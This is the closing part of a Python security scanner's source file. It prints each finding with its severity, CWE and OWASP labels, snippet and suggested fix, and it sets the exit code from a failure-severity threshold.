            print(f"\n{f['severity'].upper():<8} {f['rule']:<24} {f['file']}:{f['line']}  [{f['confidence']} confidence, {f['cwe']}, {f['owasp'].split()[0]}]")
            print(f"    > {f['snippet']}")
            print(f"    why: {f['why']}")
            print(f"    fix: {f['fix']}")
        for s in st["skipped_files"][:10]:
            print(f"skipped {s}")
        print("\n" + (", ".join(f"{v} {k}" for k, v in counts.items() if v) or "No findings") +
              ". Pattern matching only: it does not see auth, access control or business-logic flaws.")
    return 1 if any(SEV.index(f["severity"]) <= SEV.index(a.fail_on) for f in fs) else 0


if __name__ == "__main__":
    sys.exit(main())
